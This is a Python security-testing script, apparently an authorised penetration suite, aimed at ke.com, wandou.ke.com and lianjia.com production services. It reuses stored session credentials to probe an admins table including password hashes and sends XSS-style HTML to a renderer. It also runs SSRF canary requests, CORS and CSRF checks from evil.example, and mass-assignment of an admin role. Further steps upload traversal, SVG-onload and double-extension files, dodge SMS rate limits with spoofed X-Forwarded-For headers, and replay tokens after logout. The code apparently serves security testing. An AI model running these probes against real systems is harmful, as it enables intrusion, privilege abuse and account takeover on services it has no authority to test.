"""二期单账号会话态套件（在 beike-server / 视点 A 运行）。

前置：
    export CREDENTIAL_STORE=/var/lib/crm-connector/credential_store.bin   # 可选，默认即此
    python ke_round2_session.py                      # 阶段 1：只读/幂等，含登录态 KE-25/KE-26

阶段（ROUND2_PHASE 未设置时按开关推断，避免登出轮把前面的证据一起冲掉）：
    read   默认。KE-21、带 app_token 的 KE-25、换取 prd-assistant-token-prod 后的 KE-26、
           WD-01、视点 A CORS。不上传、不发短信、不登出。
    write  M3 批量赋值 + 上传/笔记。上传成功后回读能力 URL，并按客户端契约删除。
    burst  仅 ROUND2_BURST=1 时发 5 个并发读。
    sms    仅 ROUND2_SMS=1 且 ROUND2_SMS_PHONE 已设置时发 3 次。
    logout 仅 ROUND2_LOGOUT=1。放最后：CAS 登出、旧 TGC 换票、旧业务令牌复测。

高风险开关（默认全部关闭）：
    ROUND2_LOGOUT=1   真实登出（需可人工重新扫码）
    ROUND2_SMS=1      短信频控（还需 ROUND2_SMS_PHONE，单独授权窗口）
    ROUND2_OAST=xxx   受控 canary 域名；只在 read 阶段给已登录的渲染/MCP 探针使用
    ROUND2_BURST=1    并发/熔断观测

证据按阶段落盘，同名已存在则加 -rerunN，不覆盖上一轮。
红线：合成输入、零匹配写、成功即清理；id/URL 只留内存，证据不含令牌原值。
"""
from __future__ import annotations

import base64
import json
import os
import secrets
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import Cookie, CookieJar

from ke_round2_lib import (
    APP_ID, APP_MOMA, EVIDENCE_DIR, MOMA_BACKEND, WANDOU, ProbeClient, envelope_key,
    env_flag, extract_anon_apikey, extract_hmac_secret, signed_headers, synth_envelope_rows,
)

STORE_PATH = "/var/lib/crm-connector/credential_store.bin"
VIEWPOINT = "beike-server (viewpoint A; single authorized account, session plane)"
CANARY = "__round2_canary_20261123__"
ZERO_UUID = "00000000-0000-0000-0000-000000000000"
EVIL_ORIGIN = "https://evil.example"
ALLOWED_MOMA_HOSTS = {"login.ke.com", "prd-assistant-backend.ke.com", "moma.ke.com"}
PHASES = ("read", "write", "burst", "sms", "logout")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):  # noqa: ANN002, ANN003
        return None


def seed(jar: CookieJar, name: str, value: str, domain: str) -> None:
    jar.set_cookie(Cookie(0, name, value, None, False, domain, True,
                          domain.startswith("."), "/", True, True, None,
                          False, None, None, {}, False))


def load_credentials() -> tuple[dict, dict, str]:
    d = json.load(open(os.getenv("CREDENTIAL_STORE", STORE_PATH)))
    material = json.loads(base64.b64decode(d["credential_material_b64"]))
    refresh = json.loads(base64.b64decode(d["refresh_material_b64"]))
    return material, refresh, str(d["employee_principal"])


def cookie_value(jar: CookieJar, name: str) -> str | None:
    for item in jar:
        if item.name == name and item.value:
            return item.value
    return None


def evidence_name(phase: str, extra: list[str]) -> str:
    # 去重保序：burst/sms/logout 阶段会把同名 tag 再 append 一次，不能产生 -burst-burst
    tags = list(dict.fromkeys([phase, *[part for part in extra if part]]))
    base = "round2-session-2026-11-23-" + "-".join(tags)
    candidate = base + ".json"
    serial = 2
    while (EVIDENCE_DIR / candidate).exists():
        candidate = f"{base}-rerun{serial}.json"
        serial += 1
    return candidate


def resolve_phase() -> str:
    explicit = os.getenv("ROUND2_PHASE", "").strip().lower()
    if explicit:
        return explicit
    if env_flag("ROUND2_LOGOUT"):
        return "logout"
    if env_flag("ROUND2_SMS"):
        return "sms"
    if env_flag("ROUND2_BURST"):
        return "burst"
    return "read"


def exchange_app_token(ke_jar: CookieJar) -> dict[str, object]:
    """走官方 CAS 链换取文案 App Supabase access_token（值只留内存，不落盘）。"""
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPCookieProcessor(ke_jar))
    start = f"{APP_MOMA}/falcon/supabase-volc/{APP_ID}/auth/v1/authorize?provider=cas"
    url = start
    status_chain: list[dict[str, object]] = []
    token = None
    terminal_host = None
    for _ in range(8):
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        try:
            with opener.open(req, timeout=20) as r:
                status_chain.append({"http": r.status, "host": urllib.parse.urlsplit(url).netloc})
                break
        except urllib.error.HTTPError as e:
            loc = e.headers.get("Location", "")
            status_chain.append({"http": e.code,
                                 "host": urllib.parse.urlsplit(url).netloc,
                                 "location_path": urllib.parse.urlsplit(loc).path if loc else ""})
            if not loc:
                break
            if "#" in loc:
                frag = loc.split("#", 1)[1]
                qsl = urllib.parse.parse_qsl(frag)
                token = next((v for k, v in qsl if k == "access_token"), None)
                terminal_host = urllib.parse.urlsplit(loc).netloc
            # Fragment 是浏览器侧终态：token 已从 Location 取出，不能再去抓取该 URL
            # （生产 Supabase 回调默认指向 http://localhost:3000，本机无监听必拒连）。
            if token:
                break
            url = urllib.parse.urljoin(url, loc)
        except urllib.error.URLError as exc:
            # 终端跳转传输失败（如 localhost 回调）不得让整轮崩溃；换票成败只看 token。
            status_chain.append({"http": None, "host": urllib.parse.urlsplit(url).netloc,
                                 "transport_error": type(exc).__name__})
            break
    return {"ok": token is not None, "hop_count": len(status_chain),
            "chain": status_chain, "access_token": token,
            "terminal_redirect_host": terminal_host}


def exchange_moma_session(ke_jar: CookieJar) -> dict[str, object]:
    """用现有 TGC 走官方 CAS，换 prd-assistant-token-prod。不落盘令牌值。"""
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPCookieProcessor(ke_jar))
    service = MOMA_BACKEND + "/login"
    url = "https://login.ke.com/login?service=" + urllib.parse.quote(service, safe="")
    chain: list[dict[str, object]] = []
    for _ in range(6):
        host = urllib.parse.urlsplit(url).netloc
        if host not in ALLOWED_MOMA_HOSTS:
            return {"ok": False, "reason": "redirect_host_outside_allowlist", "chain": chain}
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        try:
            with opener.open(req, timeout=20) as r:
                chain.append({"http": r.status, "host": host})
                break
        except urllib.error.HTTPError as e:
            loc = e.headers.get("Location", "")
            chain.append({"http": e.code, "host": host,
                          "location_path": urllib.parse.urlsplit(loc).path if loc else ""})
            if not loc:
                break
            nxt = urllib.parse.urljoin(url, loc)
            nxt_host = urllib.parse.urlsplit(nxt).netloc
            if nxt_host not in ALLOWED_MOMA_HOSTS:
                return {"ok": False, "reason": "next_host_outside_allowlist",
                        "blocked_host": nxt_host, "chain": chain}
            url = nxt
        except Exception as exc:  # noqa: BLE001
            chain.append({"http": None, "host": host, "transport_error": type(exc).__name__})
            break
    return {"ok": cookie_value(ke_jar, "prd-assistant-token-prod") is not None,
            "hop_count": len(chain), "chain": chain}


def note_id_from(handles: dict[str, list[str]]) -> str | None:
    if handles.get("note_ids"):
        return handles["note_ids"][0]
    generic = [item for item in handles.get("generic_ids", []) if item not in {"0", "1"}]
    return generic[0] if generic else None


def main() -> int:  # noqa: PLR0915
    phase = resolve_phase()
    if phase not in PHASES:
        print(json.dumps({"error": "unknown ROUND2_PHASE", "phase": phase,
                          "allowed": list(PHASES)}, ensure_ascii=False))
        return 2

    material, refresh, principal = load_credentials()
    puzu = material["puzu_lease_token"]
    secret = extract_hmac_secret()
    apikey = extract_anon_apikey()
    supa = f"{APP_MOMA}/falcon/supabase-volc/{APP_ID}/rest/v1"
    moma_api = MOMA_BACKEND + "/api"
    cli = ProbeClient(VIEWPOINT)
    findings: dict[str, object] = {"principal_len": len(principal), "phase": phase}
    extra_tags: list[str] = []

    link_jar = CookieJar()
    for name, value in material.items():
        seed(link_jar, name, value, ".link.lianjia.com")
    ke_jar = CookieJar()
    for name in ("TGC", "TGC_Secure", "security_ticket", "login_ucid",
                 "lianjia_ssid", "lianjia_uuid"):
        if refresh.get(name):
            seed(ke_jar, name, refresh[name], ".ke.com")

    wandou_h = {"User-Agent": "Mozilla/5.0", "Accept": "application/json, text/plain, */*",
                "X-Wandou-Client-Id": "wandou-pc", "Origin": "https://wandou.ke.com",
                "Referer": "https://wandou.ke.com/chat",
                "Authorization": "Bearer " + puzu}
    wandou_post = {**wandou_h, "Content-Type": "application/json"}

    def delete_note(note_id: str, item: str) -> bool:
        rec = cli.post(item, f"{WANDOU}/api/v2/notes/delete",
                       json.dumps({"noteId": note_id}).encode(), headers=wandou_post)
        return rec.get("http") in (200, 204)

    def head_capability(urls: list[str], item: str) -> str:
        # 复刻客户端 Bs()：对厂商就本次 canary 签发的 URL 做无 Cookie HEAD，
        # 不跟跳转（ProbeClient 默认 NoRedirect），路径只存长度+哈希。
        usable = [url for url in urls if url.startswith("https://")]
        if not usable:
            return "absent"
        cli.request(item, "HEAD", usable[0],
                    headers={"User-Agent": "Mozilla/5.0", "Accept": "*/*"},
                    hide_path=True)
        return "requested"

    if phase == "read":
        app = exchange_app_token(ke_jar)
        findings["app_token_exchange"] = {k: v for k, v in app.items() if k != "access_token"}
        app_token = app.get("access_token")
        if app_token:
            user_h = {"apikey": apikey, "Authorization": "Bearer " + str(app_token)}
            cli.get("KE21-user-admins-select", f"{supa}/admins?select=id&limit=1", headers=user_h)
            cli.get("KE21-user-admins-hash",
                    f"{supa}/admins?select=id,username,password_hash&limit=1", headers=user_h)
            cli.get("KE21-user-usage-logs", f"{supa}/usage_logs?select=id&limit=1", headers=user_h)
            cli.post("KE21-user-rpc-usage-overview",
                     f"{supa}/rpc/get_usage_overview", b"{}",
                     headers={**user_h, "Content-Type": "application/json"})
            cli.request("KE21-user-patch-admins-zero-match", "PATCH",
                        f"{supa}/admins?id=eq.{ZERO_UUID}",
                        headers={**user_h, "Content-Type": "application/json",
                                 "Prefer": "return=minimal"},
                        body=json.dumps({"password_hash": CANARY}).encode())
            cli.request("KE21-user-insert-prompts-canary", "POST", f"{supa}/prompts",
                        headers={**user_h, "Content-Type": "application/json",
                                 "Prefer": "return=minimal"},
                        body=json.dumps({"name": CANARY, "content": "synthetic fixture",
                                         "platform": "general", "prompt_type": "policy_script",
                                         "email": "round2-canary@example.invalid"}).encode())
            cli.request("KE21-user-delete-prompts-canary-cleanup", "DELETE",
                        f"{supa}/prompts?name=eq.{urllib.parse.quote(CANARY)}",
                        headers={**user_h, "Prefer": "return=minimal"})
            decrypt_url = f"{APP_MOMA}/falcon/supabase-crypto/decrypt"
            dbody = json.dumps({"chat_id": APP_ID, "table_name": "prompts",
                                "rows": [{"content": synth_envelope_rows()[0]}],
                                "columns": None}).encode()
            cli.post("KE25-decrypt-user-with-key", decrypt_url, dbody,
                     headers={"Content-Type": "application/json",
                              "X-Envelope-Key": envelope_key(),
                              "apikey": apikey,
                              "Authorization": "Bearer " + str(app_token)})
        else:
            findings["KE21_user_plane"] = "blocked: app token exchange failed"
            findings["KE25_user_plane"] = "blocked: app token exchange failed; anonymous probe not sent"

        moma = exchange_moma_session(ke_jar)
        findings["moma_session_exchange"] = moma
        if moma.get("ok"):
            html_payload = json.dumps({
                "chat_id": "0", "design_type": "web",
                "html_content": "<html><body><script>window.__round2=1</script>"
                                "<iframe src=\"about:blank\"></iframe>"
                                "<img src=x onerror=window.__round2=2>"
                                f"<p>{CANARY}</p></body></html>",
            }).encode()
            moma_json = {"Content-Type": "application/json"}
            cli.post("KE26-html-image-script-iframe", f"{moma_api}/moma_agent/html-to-image",
                     html_payload, headers=moma_json, jar=ke_jar)
            oast = os.getenv("ROUND2_OAST")
            if oast:
                extra_tags.append("oast")
                cli.get("KE26-html-pdf-ssrf-canary",
                        f"{moma_api}/moma_agent/html-to-pdf?url="
                        + urllib.parse.quote("https://" + oast + "/r2") + "&chat_id=0",
                        jar=ke_jar)
                mcp_body = json.dumps({"transport": "http", "url": f"https://{oast}/mcp",
                                       "config_json": {"url": f"https://{oast}/mcp"}}).encode()
                cli.post("KE26-mcp-ssrf-canary", f"{moma_api}/connector/custom-mcp/test",
                         mcp_body, headers=moma_json, jar=ke_jar)
            else:
                findings["KE26_ssrf"] = "skipped: ROUND2_OAST not set"
            stdio_body = json.dumps({
                "transport": "stdio", "command": "round2-nonexistent-bin",
                "config_json": {"transport": "stdio", "command": "round2-nonexistent-bin",
                                "args": ["--version"]},
            }).encode()
            cli.post("KE26-mcp-stdio-rejected", f"{moma_api}/connector/custom-mcp/test",
                     stdio_body, headers=moma_json, jar=ke_jar)
            for index, body in enumerate((
                    json.dumps({"expression": "1+1"}).encode(),
                    json.dumps({"filter": "1+1", "rule_name": CANARY}).encode()), 1):
                cli.post(f"KE26-groovy-harmless-{index}",
                         f"{moma_api}/platform-api/test-groovy-filter",
                         body, headers=moma_json, jar=ke_jar)
            cli.get("M2-moma-userinfo", f"{moma_api}/user/info",
                    headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
                    jar=ke_jar)
        else:
            findings["KE26_user_plane"] = "blocked: prd-assistant-token-prod exchange failed; anonymous probe not sent"

        cli.get("WD01-stream-resume-synthetic-id",
                f"{WANDOU}/api/v3/aschat/stream/resume?streamId={secrets.token_hex(16)}",
                headers={**wandou_h, "Accept": "text/event-stream, application/json"})
        cli.get("WD01-aschat-sessions", f"{WANDOU}/api/v3/aschat/sessions?page=1&size=1",
                headers=wandou_h)
        cli.get("M2-wandou-me-before-logout", f"{WANDOU}/api/v1/users/me", headers=wandou_h)

        # 视点 A CORS：同路径 GET/OPTIONS，匿名与会话各一次。解决一期不反射 vs 二期 KE-32 反射冲突。
        cors_targets = [
            ("moma-backend", f"{moma_api}/user/info", ke_jar if moma.get("ok") else None),
            ("app-moma", f"{APP_MOMA}/falcon/city/list", None),
        ]
        preflight = {"Origin": EVIL_ORIGIN, "Access-Control-Request-Method": "GET",
                     "Access-Control-Request-Headers": "content-type"}
        for name, url, jar in cors_targets:
            cli.get(f"CORS-A-{name}-get-anon", url, headers={"Origin": EVIL_ORIGIN})
            cli.request(f"CORS-A-{name}-opt-anon", "OPTIONS", url, headers=preflight)
        if moma.get("ok"):
            cli.get("CORS-A-moma-backend-get-session", f"{moma_api}/user/info",
                    headers={"Origin": EVIL_ORIGIN}, jar=ke_jar)
            cli.request("CORS-A-moma-backend-opt-session", "OPTIONS", f"{moma_api}/user/info",
                        headers=preflight, jar=ke_jar)
        else:
            findings["CORS_A_moma_backend_session"] = "blocked: moma session exchange failed"
        if app_token:
            session_h = {"Origin": EVIL_ORIGIN, "apikey": apikey,
                         "Authorization": "Bearer " + str(app_token)}
            cli.get("CORS-A-app-moma-get-session", f"{APP_MOMA}/falcon/city/list",
                    headers=session_h)
            cli.request("CORS-A-app-moma-opt-session", "OPTIONS", f"{APP_MOMA}/falcon/city/list",
                        headers={**preflight, "apikey": apikey,
                                 "Authorization": "Bearer " + str(app_token)})
        else:
            findings["CORS_A_app_moma_session"] = "blocked: app token exchange failed"

        # urllib 发得出 Cookie，但不能代表浏览器 SameSite=Lax。KE-09 结论以 browser harness 为准。
        csrf_url = "https://lease-pz.link.lianjia.com/api/puzuHouse/puzu/house/auth/switchList"
        cli.post("KE09-csrf-cross-site-no-custom-header", csrf_url, b"{}",
                 headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json",
                          "Origin": EVIL_ORIGIN, "Referer": EVIL_ORIGIN + "/"},
                 jar=link_jar)
        cli.post("KE09-csrf-same-site-with-header", csrf_url, b"{}",
                 headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json",
                          "Origin": "https://lease-pz.link.lianjia.com",
                          "Referer": "https://lease-pz.link.lianjia.com/",
                          "X-Requested-With": "XMLHttpRequest"},
                 jar=link_jar)
        findings["KE09_note"] = "urllib contrast only; SameSite conclusion is ke_round2_browser_harness.py"

    elif phase == "write":
        ma_body = json.dumps({
            "round2_probe": True, "role": "admin", "is_admin": True,
            "orgId": ZERO_UUID, "quota": 999999,
        }).encode()
        cli.post("M3-mass-assignment-config", "https://wandou.ke.com/api/v3/aschat/config",
                 ma_body, headers=wandou_post)
        cli.get("M3-mass-assignment-readback", "https://wandou.ke.com/api/v3/aschat/config",
                headers=wandou_h)
        cli.get("M3-users-me-shape", "https://wandou.ke.com/api/v1/users/me", headers=wandou_h)

        boundary = "----round2b"
        files = [
            ("M3-upload-html", "round2.html", "text/html", b"<html><script>1</script></html>"),
            ("M3-upload-svg", "round2.svg", "image/svg+xml",
             b"<svg xmlns='http://www.w3.org/2000/svg' onload='window.__r2=1'/>"),
            ("M3-upload-double-ext", "round2.php.jpg", "image/jpeg", b"round2-fixture"),
            ("M3-upload-traversal", "../../round2.txt", "text/plain", b"round2-fixture"),
        ]
        upload_results: list[dict[str, object]] = []
        for item, fname, ctype, content in files:
            body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; "
                    f"filename=\"{fname}\"\r\nContent-Type: {ctype}\r\n\r\n").encode() + content + \
                   f"\r\n--{boundary}--\r\n".encode()
            handles: dict[str, list[str]] = {}
            rec = cli.post(item, f"{WANDOU}/api/v2/note-files/upload", body,
                           headers={"Content-Type": f"multipart/form-data; boundary={boundary}",
                                    "X-Wandou-Client-Id": "wandou-pc",
                                    "Authorization": "Bearer " + puzu},
                           handles=handles)
            file_ids = list(handles.get("file_ids") or [])
            if not file_ids:
                file_ids = [value for value in handles.get("generic_ids") or [] if len(value) >= 8]
            capability = head_capability(handles.get("urls") or [], item + "-capability-head")
            cleanup = "no_file_id"
            if rec.get("http") in (200, 201) and file_ids:
                bind_handles: dict[str, list[str]] = {}
                bind = cli.post(item + "-bind-note", f"{WANDOU}/api/v2/notes/create-image",
                                json.dumps({"files": [{"fileId": file_ids[0]}]}).encode(),
                                headers=wandou_post, handles=bind_handles)
                bound_id = note_id_from(bind_handles)
                if bind.get("http") in (200, 201) and bound_id:
                    head_capability(bind_handles.get("urls") or [], item + "-note-capability-head")
                    cli.get(item + "-note-detail", f"{WANDOU}/api/v2/notes/detail/{bound_id}",
                            headers=wandou_h, hide_path=True)
                    cleanup = "deleted" if delete_note(bound_id, item + "-note-delete") else "delete_failed"
                else:
                    cleanup = "bind_failed"
            upload_results.append({"item": item, "http": rec.get("http"),
                                   "biz": {k: v for k, v in rec.items() if k.startswith("biz_")},
                                   "keys": rec.get("top_keys"), "data_shape": rec.get("data_shape"),
                                   "file_id_present": bool(file_ids),
                                   "capability_url": capability, "cleanup": cleanup})
        findings["M3_uploads"] = upload_results

        note_handles: dict[str, list[str]] = {}
        note_rec = cli.post("M3-note-create-canary", f"{WANDOU}/api/v2/notes/create-text",
                            json.dumps({"content": CANARY, "title": CANARY}).encode(),
                            headers=wandou_post, handles=note_handles)
        created = note_id_from(note_handles)
        note_cleanup = "no_note_id"
        note_capability = "absent"
        if note_rec.get("http") in (200, 201) and created:
            note_capability = head_capability(note_handles.get("urls") or [],
                                              "M3-note-capability-head")
            cli.get("M3-note-detail-canary", f"{WANDOU}/api/v2/notes/detail/{created}",
                    headers=wandou_h, hide_path=True)
            note_cleanup = "deleted" if delete_note(created, "M3-note-delete-canary") else "delete_failed"
        findings["M3_note_create"] = {"http": note_rec.get("http"),
                                      "shape": note_rec.get("data_shape"),
                                      "keys": note_rec.get("top_keys"),
                                      "note_id_present": created is not None,
                                      "capability_url": note_capability,
                                      "cleanup": note_cleanup}

    elif phase == "burst":
        if not env_flag("ROUND2_BURST"):
            findings["M4_burst"] = "skipped: ROUND2_BURST is not 1"
        else:
            extra_tags.append("burst")
            import concurrent.futures
            chat_url = f"{APP_MOMA}/falcon/ai_endpoints/v1/chat/completions"

            def one(idx: int) -> dict[str, object]:
                payload = json.dumps({"model": "gpt-3.5-turbo",
                                      "messages": [{"role": "user", "content": "ping"}],
                                      "max_tokens": 1}).encode()
                return cli.post(f"M4-llm-burst-{idx}", chat_url, payload,
                                headers=signed_headers("POST", chat_url, secret))

            with concurrent.futures.ThreadPoolExecutor(max_workers=5) as pool:
                list(pool.map(one, range(1, 6)))
            cli.get("M4-aschat-config-burst-read", f"{WANDOU}/api/v3/aschat/config",
                    headers=wandou_h)

    elif phase == "sms":
        phone = os.getenv("ROUND2_SMS_PHONE")
        if not (env_flag("ROUND2_SMS") and phone):
            findings["M5_sms"] = "skipped: ROUND2_SMS/ROUND2_SMS_PHONE not set; zero requests"
        else:
            extra_tags.append("sms")
            send_url = f"{moma_api}/customer_auth/send_code"
            for index, xff in enumerate((None, "10.0.0.1", "10.0.0.2"), 1):
                hdr = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
                if xff:
                    hdr["X-Forwarded-For"] = xff
                cli.post(f"M5-sms-rate-{index}", send_url,
                         json.dumps({"phone": phone}).encode(), headers=hdr)

    elif phase == "logout":
        if not env_flag("ROUND2_LOGOUT"):
            findings["M2_logout"] = "blocked: ROUND2_PHASE=logout but ROUND2_LOGOUT is not 1; zero logout requests"
        else:
            extra_tags.append("logout")
            moma = exchange_moma_session(ke_jar)
            findings["moma_session_exchange"] = moma
            old_moma = cookie_value(ke_jar, "prd-assistant-token-prod")
            # 登出前备份 TGC 族。/logout 的 Set-Cookie 会让 urllib 自动清掉 ke_jar 里的票据，
            # 直接拿 ke_jar 复测等于「无 Cookie 访问登录页」，服务端没真吊销也会返回登录页 200。
            tgc_backup = {name: cookie_value(ke_jar, name)
                          for name in ("TGC", "TGC_Secure", "security_ticket")
                          if cookie_value(ke_jar, name)}
            if moma.get("ok"):
                cli.get("M2-moma-userinfo-pre-logout", f"{moma_api}/user/info",
                        headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
                        jar=ke_jar)
            cli.get("M2-wandou-me-pre-logout", f"{WANDOU}/api/v1/users/me", headers=wandou_h)
            pre = cli.get("M2-tgc-exchange-pre-logout",
                          "https://login.ke.com/login?service=" + urllib.parse.quote(
                              "https://lease-pz.link.lianjia.com/login?gotoURL=%252F", safe=""),
                          jar=ke_jar)
            cli.get("M2-cas-logout", "https://login.ke.com/logout", jar=ke_jar)
            findings["M2_logout_pre_status"] = pre.get("http")
            # 用登出前备份的旧票据种入全新 jar 独立重放，保证请求确实带着旧 TGC。
            # 备份为空时宁可阻塞，也不发无 Cookie 请求制造「假防线有效」。
            if not tgc_backup:
                findings["M2_tgc_replay"] = {
                    "method": "blocked: no TGC/TGC_Secure/security_ticket in pre-logout jar; post-logout request not sent",
                    "backed_up_names": [],
                }
            else:
                tgc_replay = CookieJar()
                for name, value in tgc_backup.items():
                    seed(tgc_replay, name, value, ".ke.com")
                cli.get("M2-tgc-exchange-post-logout",
                        "https://login.ke.com/login?service=" + urllib.parse.quote(
                            "https://lease-pz.link.lianjia.com/login?gotoURL=%252F", safe=""),
                        jar=tgc_replay)
                findings["M2_tgc_replay"] = {
                    "method": "pre-logout TGC/TGC_Secure/security_ticket snapshot replayed in fresh jar",
                    "backed_up_names": sorted(tgc_backup),
                }
            # 登出响应可能清掉 jar 里的旧 Cookie。复测必须用登出前抄下的值，重新种到干净 jar。
            if old_moma:
                replay = CookieJar()
                seed(replay, "prd-assistant-token-prod", old_moma, ".ke.com")
                cli.get("KE24-moma-userinfo-old-token", f"{moma_api}/user/info",
                        headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
                        jar=replay)
            else:
                findings["KE24_moma"] = "blocked: prd-assistant-token-prod was not issued before logout"
            cli.get("KE24-wandou-me-old-token", f"{WANDOU}/api/v1/users/me", headers=wandou_h)
            findings["KE24_note"] = "old puzu_lease_token and old prd-assistant-token-prod replayed after CAS logout; re-scan required to restore the credential store"

    path = cli.save(evidence_name(phase, extra_tags), f"M1-M5-session-{phase}", findings)
    print(json.dumps({"evidence": str(path), "phase": phase, "requests": len(cli.ledger)},
                     ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
